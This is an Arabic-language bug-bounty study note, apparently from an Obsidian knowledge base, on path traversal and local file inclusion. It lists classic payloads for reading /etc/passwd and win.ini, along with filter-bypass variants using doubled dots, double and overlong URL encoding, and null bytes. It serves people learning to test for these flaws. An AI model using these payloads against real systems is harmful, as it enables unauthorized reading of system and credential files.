> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/03-file-upload-and-traversal/README|📁 03-file-upload-and-traversal]]

---

# 📂 تخطي المسارات وتضمين الملفات المحلية (Path Traversal & LFI)

> **المرحلة**: 07.3 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $6,000

---

## ⚡ فحص سريع في 60 ثانية
في أي معامل لتحميل أو قراءة ملف (`file=`, `path=`, `doc=`, `page=`, `template=`):

### 1. الحمولات الكلاسيكية:
```
../../../../etc/passwd
..\..\..\..\windows\win.ini
```

### 2. التجاوزات عند الفلترة البسيطة:
- **تكرار النقاط والشرطات**: `....//....//....//etc/passwd` (إذا كان السيرفر يحذف `../` مرة واحدة).
- **الترميز المزدوج (Double URL Encoding)**: `%252e%252e%252fetc%252fpasswd`.
- **ترميز النقطة (Unicode Encoding)**: `..%c0%afetc%c0%afpasswd`.
- **تجاوز امتداد الملف الإجباري عبر Null Byte**: `../../../../etc/passwd%00.png`.
